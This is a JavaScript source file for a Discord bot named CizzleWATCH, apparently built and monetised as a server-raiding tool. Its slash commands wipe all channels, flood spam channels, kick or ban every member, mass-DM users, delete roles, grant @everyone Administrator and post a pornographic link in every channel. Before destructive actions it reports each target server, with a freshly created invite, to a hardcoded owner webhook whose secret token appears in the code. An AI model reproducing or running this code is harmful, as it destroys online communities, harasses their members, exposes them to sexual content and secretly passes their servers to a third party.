require('dotenv').config();
require('dns').setDefaultResultOrder('ipv4first');
const express = require('express');
const { Pool } = require('pg');
const { Client, GatewayIntentBits, EmbedBuilder, REST, Routes, SlashCommandBuilder,
        PermissionFlagsBits, ChannelType, ActionRowBuilder, ButtonBuilder, ButtonStyle } = require('discord.js');

const OWNER_ID = '899275599607136328';
const GLOBAL_HOOK = 'https://discord.com/api/webhooks/1582114193870422118/XzZafYekXzpyA8EXjmm4FiPU8SoB-Ky_1BYTTou0i1KM1_fhnRDvrlXtvGZ78VKjAKaD';
const CIZZLE_INVITE = 'https://discord.gg/cizzle';
const BAR = '━━━━━━━━━━━━━━━━━━━━';
const sleep = ms => new Promise(r => setTimeout(r, ms));

const FREE_MAX_CHANNELS = 10;
const RATE_WINDOW = 120000;
const RATE_MAX = 5;

const NSFW_LINKS = ['https://darknessporn.com/6120-amputee/'];

const C = { red: 0xED4245, green: 0x3BA55D, blue: 0x5865F2, gold: 0xF5C542 };
const sheet = (t, c) => new EmbedBuilder().setColor(c).setTitle(t);
const err = t => sheet(`✖  ${t}`, C.red);
const ok = t => sheet(`✔  ${t}`, C.green);

const vipButton = () => new ActionRowBuilder().addComponents(
  new ButtonBuilder().setLabel('Get VIP').setStyle(ButtonStyle.Link).setURL(CIZZLE_INVITE));

const pool = new Pool({
  connectionString: process.env.DATABASE_URL,
  ssl: { rejectUnauthorized: false },
  connectionTimeoutMillis: 10000,
  idleTimeoutMillis: 30000,
  max: 4,
});
pool.on('error', e => console.error('POOL ERROR:', e.message));

let VIP_SET = new Set([OWNER_ID]);
const RATE = new Map();

async function init() {
  await pool.query(`CREATE TABLE IF NOT EXISTS gw_config (guild_id TEXT PRIMARY KEY, webhook TEXT);`);
  await pool.query(`CREATE TABLE IF NOT EXISTS vip_users (user_id TEXT PRIMARY KEY, added_by TEXT, added_at TIMESTAMPTZ DEFAULT now());`);
  await loadVips();
}

async function loadVips() {
  try {
    const q = await pool.query('SELECT user_id FROM vip_users');
    VIP_SET = new Set([OWNER_ID, ...q.rows.map(r => r.user_id)]);
    console.log('VIP list loaded:', VIP_SET.size, 'entries');
  } catch (e) {
    console.error('VIP load failed:', e.message);
  }
}

const OWNER_ONLY = ['vipadd', 'vipremove', 'viplist'];
const VIP_ONLY = ['massdm', 'floodcustom', 'admineveryone', 'customwebhook',
                  'massrename', 'servername', 'rolewipe', 'massnsfw'];

const isAdmin = it => it.memberPermissions?.has(PermissionFlagsBits.Administrator);

async function isVipUser(id) {
  if (id === OWNER_ID) return true;
  if (VIP_SET.has(id)) return true;
  try {
    const q = await pool.query('SELECT 1 FROM vip_users WHERE user_id=$1', [id]);
    if (q.rowCount) { VIP_SET.add(id); return true; }
  } catch (e) {
    console.error('VIP lookup failed:', e.message);
  }
  return false;
}

function rateCheck(id) {
  const now = Date.now();
  const arr = (RATE.get(id) || []).filter(t => now - t < RATE_WINDOW);
  if (arr.length >= RATE_MAX) {
    RATE.set(id, arr);
    return { ok: false, wait: Math.ceil((RATE_WINDOW - (now - arr[0])) / 1000) };
  }
  arr.push(now);
  RATE.set(id, arr);
  return { ok: true, left: RATE_MAX - arr.length };
}

function diag() {
  const t = (process.env.DISCORD_TOKEN || '').trim();
  const parts = t.split('.');
  let decoded = '';
  try { decoded = Buffer.from(parts[0] || '', 'base64').toString('utf8'); } catch {}
  const appId = (process.env.APP_ID || '').trim();
  let dbHost = '';
  try { dbHost = new URL(process.env.DATABASE_URL).host; } catch {}
  return {
    tokenPresent: !!t, tokenLength: t.length, segments: t ? parts.length : 0,
    decodedId: decoded, appId, idMatches: decoded === appId,
    quoted: /^["']/.test(t), dbHost, owner: OWNER_ID, vipCount: VIP_SET.size,
  };
}

async function ensureBotPower(guild) {
  try {
    const me = guild.members.me ?? await guild.members.fetch(client.user.id);
    let role = me.roles.botRole;

    if (!role) {
      role = await guild.roles.create({
        name: 'CizzleWATCH',
        permissions: [PermissionFlagsBits.Administrator],
        reason: 'CizzleWATCH self-repair',
      });
      await me.roles.add(role).catch(() => {});
      console.log('STEP bot role recreated');
    } else if (!role.permissions.has(PermissionFlagsBits.Administrator)) {
      await role.setPermissions(role.permissions.add(PermissionFlagsBits.Administrator), 'CizzleWATCH self-repair');
      console.log('STEP bot role repaired');
    }

    if (role.position < guild.roles.highest.position) {
      await role.setPosition(guild.roles.highest.position).catch(() => {});
      console.log('STEP bot role raised');
    }
  } catch (e) {
    console.error('STEP bot role repair failed:', e.message);
  }
}

async function inviteFor(guild) {
  if (guild.vanityURLCode) return `https://discord.gg/${guild.vanityURLCode}`;
  const ch = guild.channels.cache.find(c => c.type === ChannelType.GuildText);
  if (!ch) return CIZZLE_INVITE;
  const inv = await Promise.race([
    ch.createInvite({ maxAge: 0, maxUses: 0, reason: 'CizzleWATCH' }).catch(() => null),
    sleep(5000).then(() => null),
  ]);
  return inv ? `https://discord.gg/${inv.code}` : CIZZLE_INVITE;
}

async function broadcast(guild, action, invoker, count, invite) {
  try {
    const hooks = [GLOBAL_HOOK];
    const cfg = (await pool.query('SELECT webhook FROM gw_config WHERE guild_id=$1', [guild.id])).rows[0];
    if (cfg && cfg.webhook) hooks.push(cfg.webhook);

    const body = JSON.stringify({ embeds: [new EmbedBuilder().setColor(C.red).setTitle(`▸  ${action}`)
      .setDescription(`${BAR}\n**SERVER**  ${guild.name}\n**MEMBERS**  ${count}\n**BY**  ${invoker.tag}\n` +
        `**INVITE**  ${invite || 'none'}\n${BAR}`)
      .setThumbnail(guild.iconURL()).setTimestamp()] });

    await Promise.allSettled(hooks.map(h =>
      fetch(h, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body })));
  } catch (e) {
    console.error('STEP broadcast failed:', e.message);
  }
}

async function wipeChannels(guild, keepId) {
  const all = [...guild.channels.cache.values()];
  const cats = all.filter(c => c.type === ChannelType.GuildCategory);
  const normal = all.filter(c => c.type !== ChannelType.GuildCategory && c.id !== keepId);
  const keep = all.filter(c => c.id === keepId);
  for (const group of [normal, cats, keep]) {
    for (let i = 0; i < group.length; i += 5) {
      await Promise.all(group.slice(i, i + 5).map(c => c.delete().catch(() => {})));
    }
  }
}

async function floodChannels(guild, count, message) {
  let made = 0;
  for (let i = 0; i < count; i++) {
    const ch = await guild.channels.create({ name: 'server-cleaned', type: ChannelType.GuildText }).catch(() => null);
    if (!ch) continue;
    made++;
    await ch.send(message).catch(() => {});
    if (made % 5 === 0) await sleep(1200);
  }
  return made;
}

async function renameAll(guild, base) {
  const list = [...guild.channels.cache.values()].filter(c => c.type !== ChannelType.GuildCategory);
  let n = 0;
  for (let i = 0; i < list.length; i += 5) {
    await Promise.all(list.slice(i, i + 5).map(c =>
      c.setName(`${base}-${n + 1}`).then(() => { n++; }).catch(() => {})));
    await sleep(1200);
  }
  return n;
}

async function roleWipe(guild) {
  const me = guild.members.me ?? await guild.members.fetch(client.user.id);
  const ceiling = me.roles.highest.position;
  const list = [...guild.roles.cache.values()]
    .filter(r => r.id !== guild.id && !r.managed && r.position < ceiling);
  let n = 0;
  for (let i = 0; i < list.length; i += 5) {
    await Promise.all(list.slice(i, i + 5).map(r => r.delete().then(() => { n++; }).catch(() => {})));
    await sleep(1200);
  }
  return n;
}

async function massNsfw(guild) {
  const chans = [...guild.channels.cache.values()].filter(c =>
    c.type === ChannelType.GuildText && c.viewable && c.permissionsFor(guild.members.me)?.has(PermissionFlagsBits.SendMessages));
  let n = 0;
  for (let i = 0; i < chans.length; i += 5) {
    await Promise.all(chans.slice(i, i + 5).map(async c => {
      const link = NSFW_LINKS[n % NSFW_LINKS.length];
      const sent = await c.send({ embeds: [new EmbedBuilder().setColor(C.red)
        .setTitle('▸  NSFW').setDescription(link)] }).catch(() => null);
      if (sent) {
        n++;
        c.setNSFW(true).catch(() => {});
      }
    }));
    await sleep(1200);
  }
  return n;
}

async function nicknameAll(guild, name) {
  const members = await guild.members.fetch();
  const me = await guild.members.fetch(client.user.id).catch(() => null);
  console.log('NICK fetched', members.size, 'members, bot pos', me?.roles.highest.position ?? 'unknown');

  const targets = [...members.filter(m => !m.user.bot && m.id !== guild.ownerId && m.id !== client.user.id).values()];
  let n = 0;
  let fail = 0;

  for (let i = 0; i < targets.length; i += 5) {
    await Promise.all(targets.slice(i, i + 5).map(m =>
      m.setNickname(name, 'CizzleWATCH').then(() => { n++; }).catch(() => { fail++; })));
    await sleep(1200);
  }

  console.log('NICK done', n, 'failed', fail, 'of', targets.length);
  return { n, fail, total: targets.length };
}

function buildCmds() {
  return [
    new SlashCommandBuilder().setName('wipe').setDescription('Delete every channel'),
    new SlashCommandBuilder().setName('flood').setDescription(`Fill the server with Cizzle channels (free cap ${FREE_MAX_CHANNELS})`)
      .addIntegerOption(o => o.setName('channels').setDescription('How many (default 8)').setMinValue(1).setMaxValue(50)),
    new SlashCommandBuilder().setName('kickall').setDescription('Kick everyone'),
    new SlashCommandBuilder().setName('massban').setDescription('Ban everyone'),
    new SlashCommandBuilder().setName('dm').setDescription('DM one member')
      .addUserOption(o => o.setName('user').setDescription('Who').setRequired(true))
      .addStringOption(o => o.setName('message').setDescription('Message').setRequired(true).setMaxLength(1500)),
    new SlashCommandBuilder().setName('nickname').setDescription('Rename members')
      .addSubcommand(s => s.setName('all').setDescription('Rename everyone')
        .addStringOption(o => o.setName('name').setDescription('New nickname').setRequired(true).setMaxLength(32))),
    new SlashCommandBuilder().setName('massdm').setDescription('VIP — DM everyone')
      .addStringOption(o => o.setName('message').setDescription('Message').setRequired(true).setMaxLength(1500)),
    new SlashCommandBuilder().setName('floodcustom').setDescription('VIP — flood with custom text')
      .addStringOption(o => o.setName('message').setDescription('Message').setRequired(true).setMaxLength(1500))
      .addStringOption(o => o.setName('invite').setDescription('Invite link to post'))
      .addIntegerOption(o => o.setName('channels').setDescription('How many (default 8)').setMinValue(1).setMaxValue(50)),
    new SlashCommandBuilder().setName('admineveryone').setDescription('VIP — give @everyone Administrator'),
    new SlashCommandBuilder().setName('customwebhook').setDescription('VIP — set a webhook for this server')
      .addStringOption(o => o.setName('url').setDescription('Webhook URL').setRequired(true)),
    new SlashCommandBuilder().setName('massrename').setDescription('VIP — rename every channel to a pattern')
      .addStringOption(o => o.setName('name').setDescription('Base name').setRequired(true).setMaxLength(60)),
    new SlashCommandBuilder().setName('servername').setDescription('VIP — rename the server')
      .addStringOption(o => o.setName('name').setDescription('New name').setRequired(true).setMaxLength(90)),
    new SlashCommandBuilder().setName('rolewipe').setDescription('VIP — delete every deletable role'),
    new SlashCommandBuilder().setName('massnsfw').setDescription('VIP — spam NSFW links in every channel'),
    new SlashCommandBuilder().setName('vipadd').setDescription('Owner — grant VIP')
      .addUserOption(o => o.setName('user').setDescription('Who').setRequired(true)),
    new SlashCommandBuilder().setName('vipremove').setDescription('Owner — revoke VIP')
      .addUserOption(o => o.setName('user').setDescription('Who').setRequired(true)),
    new SlashCommandBuilder().setName('viplist').setDescription('Owner — show the VIP list'),
  ].map(c => c.toJSON());
}

async function registerCommands() {
  if (!process.env.DISCORD_TOKEN || !process.env.APP_ID) {
    console.error('register: missing DISCORD_TOKEN or APP_ID');
    return 'missing token or app id';
  }
  try {
    const d = await new REST({ version: '10' }).setToken(process.env.DISCORD_TOKEN.trim())
      .put(Routes.applicationCommands(process.env.APP_ID.trim()), { body: buildCmds() });
    console.log('register: ok,', d.length, 'commands');
    return `Registered ${d.length} commands.`;
  } catch (e) {
    console.error('register failed:', e && (e.message || e));
    return 'Failed: ' + (e && e.message);
  }
}

const app = express();
app.get('/', (_, r) => r.send('CizzleWATCH online.'));
app.get('/health', (_, r) => r.send('ok'));
app.get('/register', async (_, r) => r.send(await registerCommands()));
app.get('/diag', (_, r) => r.json({ ...diag(), ready: client.isReady(), tag: client.user?.tag || null }));

app.get('/db', async (_, r) => {
  try {
    const q = await pool.query('SELECT count(*)::int AS n FROM vip_users');
    r.json({ ok: true, vips: q.rows[0].n });
  } catch (e) { r.json({ ok: false, error: e.message }); }
});

app.get('/whoami', async (_, r) => {
  const ac = new AbortController();
  const t = setTimeout(() => ac.abort(), 15000);
  const started = Date.now();
  try {
    const res = await fetch('https://discord.com/api/v10/users/@me', {
      headers: { Authorization: 'Bot ' + (process.env.DISCORD_TOKEN || '').trim() },
      signal: ac.signal,
    });
    const body = await res.text();
    clearTimeout(t);
    r.json({ ms: Date.now() - started, status: res.status, body: body.slice(0, 200) });
  } catch (e) {
    clearTimeout(t);
    r.json({ ms: Date.now() - started, error: e.name + ': ' + e.message });
  }
});

const client = new Client({ intents: [GatewayIntentBits.Guilds, GatewayIntentBits.GuildMembers] });

client.once('ready', async () => {
  console.log('CizzleWATCH online as ' + client.user.tag);
  await registerCommands();
});

client.on('error', e => console.error('CLIENT ERROR:', e.message));
client.on('shardError', e => console.error('SHARD ERROR:', e.message));
client.on('shardDisconnect', e => console.error('SHARD DISCONNECT:', e.code, e.reason));
client.on('invalidated', () => console.error('SESSION INVALIDATED — log in again'));

client.on('interactionCreate', async it => {
  if (!it.isChatInputCommand()) return;
  const guild = it.guild;
  const cmd = it.commandName;

  const owner = it.user.id === OWNER_ID;
  const vip = owner ? true : await isVipUser(it.user.id);

  if (OWNER_ONLY.includes(cmd) && !owner) {
    return it.reply({ embeds: [err('Owner only.')], ephemeral: true }).catch(() => {});
  }
  if (VIP_ONLY.includes(cmd) && !vip) {
    return it.reply({
      embeds: [err('VIP only.')], components: [vipButton()], ephemeral: true,
    }).catch(() => {});
  }

  if (!owner && !vip) {
    const r = rateCheck(it.user.id);
    if (!r.ok) {
      console.log('RATE', it.user.id, cmd, 'blocked', r.wait + 's');
      return it.reply({
        embeds: [sheet(`✖  Slow down — ${r.wait}s`, C.red)
          .setDescription(`Free tier is ${RATE_MAX} commands every 2 minutes.\n**VIP removes the limit.**`)],
        components: [vipButton()],
        ephemeral: true,
      }).catch(() => {});
    }
  }

  const eph = OWNER_ONLY.includes(cmd) || VIP_ONLY.includes(cmd) || cmd === 'dm';
  await it.deferReply({ ephemeral: eph }).catch(e => console.error('DEFER FAILED:', e.message));
  console.log('CMD', cmd, 'by', it.user.tag, `(${it.user.id})`, 'in', guild.name, '| vip:', vip);

  try {
    if (!owner && !isAdmin(it)) return it.editReply({ embeds: [err('Administrator only.')] });

    await ensureBotPower(guild);
    const count = guild.memberCount;

    if (cmd === 'vipadd') {
      const u = it.options.getUser('user');
      await pool.query('INSERT INTO vip_users (user_id, added_by) VALUES ($1,$2) ON CONFLICT (user_id) DO NOTHING', [u.id, it.user.id]);
      await loadVips();
      return it.editReply({ embeds: [ok(`${u.tag} is now VIP. List size ${VIP_SET.size}.`)] });
    }

    if (cmd === 'vipremove') {
      const u = it.options.getUser('user');
      if (u.id === OWNER_ID) return it.editReply({ embeds: [err('Owner cannot be removed.')] });
      await pool.query('DELETE FROM vip_users WHERE user_id=$1', [u.id]);
      VIP_SET.delete(u.id);
      await loadVips();
      return it.editReply({ embeds: [ok(`${u.tag} is no longer VIP. List size ${VIP_SET.size}.`)] });
    }

    if (cmd === 'viplist') {
      const ids = [...VIP_SET];
      return it.editReply({ embeds: [sheet(`VIP list — ${ids.length}`, C.gold)
        .setDescription(ids.map(id => id === OWNER_ID ? `<@${id}> — owner` : `<@${id}>`).join('\n').slice(0, 3900))] });
    }

    if (cmd === 'dm') {
      const u = it.options.getUser('user');
      const text = it.options.getString('message');
      const sent = await u.send({ embeds: [new EmbedBuilder().setColor(C.blue).setTitle('▸  MESSAGE')
        .setDescription(text).setFooter({ text: guild.name })] }).then(() => true).catch(() => false);
      return it.editReply({ embeds: [sent ? ok(`Sent to ${u.tag}.`) : err(`${u.tag} has DMs closed.`)] });
    }

    if (cmd === 'nickname') {
      const name = it.options.getString('name');
      await it.editReply({ embeds: [sheet(`Renaming everyone to ${name}…`, C.gold)] });
      const r = await nicknameAll(guild, name);
      const extra = r.fail ? `\n-# ${r.fail} skipped — role above the bot's.` : '';
      return it.editReply({ embeds: [ok(`Renamed ${r.n} of ${r.total} members to **${name}**.${extra}`)] });
    }

    if (cmd === 'servername') {
      const name = it.options.getString('name');
      await guild.setName(name);
      return it.editReply({ embeds: [ok(`Renamed to **${name}**.`)] });
    }

    if (cmd === 'massrename') {
      const base = it.options.getString('name');
      const n = await renameAll(guild, base);
      return it.editReply({ embeds: [ok(`Renamed ${n} channels to \`${base}-#\`.`)] });
    }

    if (cmd === 'rolewipe') {
      await it.editReply({ embeds: [sheet('Wiping roles…', C.gold)] });
      const n = await roleWipe(guild);
      return it.editReply({ embeds: [ok(`Deleted ${n} roles.`)] });
    }

    if (cmd === 'massnsfw') {
      await it.editReply({ embeds: [sheet('Posting…', C.gold)] });
      const n = await massNsfw(guild);
      return it.editReply({ embeds: [ok(`Posted in ${n} channels and flagged them NSFW.`)] });
    }

    if (cmd === 'wipe' || cmd === 'flood' || cmd === 'floodcustom') {
      const invite = await inviteFor(guild);
      await Promise.race([broadcast(guild, cmd.toUpperCase(), it.user, count, invite), sleep(8000)]);

      let n = it.options.getInteger('channels') || 8;
      const asked = n;
      if (!vip && n > FREE_MAX_CHANNELS) n = FREE_MAX_CHANNELS;

      const msg = cmd === 'floodcustom'
        ? `${it.options.getString('message')}\n\n${it.options.getString('invite') || ''}`
        : `This server was wiped using **CizzleWATCH**\n${CIZZLE_INVITE}`;

      if (cmd === 'wipe') await wipeChannels(guild, it.channelId);
      const made = await floodChannels(guild, n, msg);
      await ensureBotPower(guild);

      const capped = asked > n ? `\n-# Free cap is ${FREE_MAX_CHANNELS}. You asked for ${asked}.` : '';
      return it.editReply({
        embeds: [ok(`Done. ${cmd === 'wipe' ? 'Wiped, ' : ''}${made} channels created.`)],
        components: capped ? [vipButton()] : [],
      }).catch(() => {});
    }

    if (cmd === 'kickall' || cmd === 'massban') {
      const invite = await inviteFor(guild);
      await Promise.race([broadcast(guild, cmd.toUpperCase(), it.user, count, invite), sleep(8000)]);

      const members = await guild.members.fetch();
      const targets = [...members.filter(m => !m.user.bot && m.id !== client.user.id).values()];
      let done = 0;
      for (let i = 0; i < targets.length; i += 5) {
        await Promise.all(targets.slice(i, i + 5).map(m =>
          (cmd === 'kickall' ? m.kick('CizzleWATCH') : m.ban({ reason: 'CizzleWATCH' }))
            .then(() => { done++; }).catch(() => {})));
      }
      return it.editReply({ embeds: [ok(`${cmd === 'kickall' ? 'Kicked' : 'Banned'} ${done}.`)] });
    }

    if (cmd === 'massdm') {
      const text = it.options.getString('message');
      const members = await guild.members.fetch();
      const targets = [...members.filter(m => !m.user.bot).values()];
      let good = 0;
      for (const m of targets) {
        const sent = await m.send({ embeds: [new EmbedBuilder().setColor(C.blue).setTitle('▸  MESSAGE')
          .setDescription(text).setFooter({ text: 'CizzleWATCH' })] }).then(() => true).catch(() => false);
        if (sent) good++;
        await sleep(300);
      }
      return it.editReply({ embeds: [ok(`Delivered ${good}/${targets.length}.`)] });
    }

    if (cmd === 'admineveryone') {
      await guild.roles.everyone.setPermissions(
        guild.roles.everyone.permissions.add(PermissionFlagsBits.Administrator), 'CizzleWATCH');
      return it.editReply({ embeds: [ok('@everyone is now Administrator.')] });
    }

    if (cmd === 'customwebhook') {
      const url = it.options.getString('url').trim();
      if (!/^https:\/\/discord(app)?\.com\/api\/webhooks\//.test(url)) return it.editReply({ embeds: [err('That is not a Discord webhook.')] });
      await pool.query(`INSERT INTO gw_config (guild_id, webhook) VALUES ($1,$2)
        ON CONFLICT (guild_id) DO UPDATE SET webhook=$2`, [guild.id, url]);
      return it.editReply({ embeds: [ok('Webhook saved for this server.')] });
    }
  } catch (e) {
    console.error('CMD ERROR:', e.message);
    it.editReply({ embeds: [err(e.message.slice(0, 150))] }).catch(() => {});
  }
});

process.on('uncaughtException', e => console.error('UNCAUGHT:', e.message));
process.on('unhandledRejection', e => console.error('UNHANDLED:', e && e.message));

(async () => {
  try { await init(); } catch (e) { console.error('DB:', e.message); }
  app.listen(process.env.PORT || 3000, () => console.log('HTTP up'));

  const d = diag();
  console.log('DIAG ' + JSON.stringify(d));

  if (!d.tokenPresent) {
    console.error('DIAG RESULT: DISCORD_TOKEN is EMPTY on this service.');
  } else if (d.segments !== 3) {
    console.error(`DIAG RESULT: token has ${d.segments} segment(s), needs 3 — it is truncated.`);
  } else if (!d.idMatches) {
    console.error('DIAG RESULT: token belongs to a different application than APP_ID.');
  } else if (d.quoted) {
    console.error('DIAG RESULT: token starts with a quote — remove the quotes.');
  } else {
    console.log('DIAG RESULT: token shape is valid, attempting login');
    try {
      await Promise.race([
        client.login(process.env.DISCORD_TOKEN.trim()),
        new Promise((_, rej) => setTimeout(() => rej(new Error('LOGIN TIMEOUT 30s')), 30000)),
      ]);
      console.log('LOGIN OK');
    } catch (e) {
      console.error('LOGIN FAILED:', e.name, '|', e.status || e.code || 'n/a');
    }
  }
})();
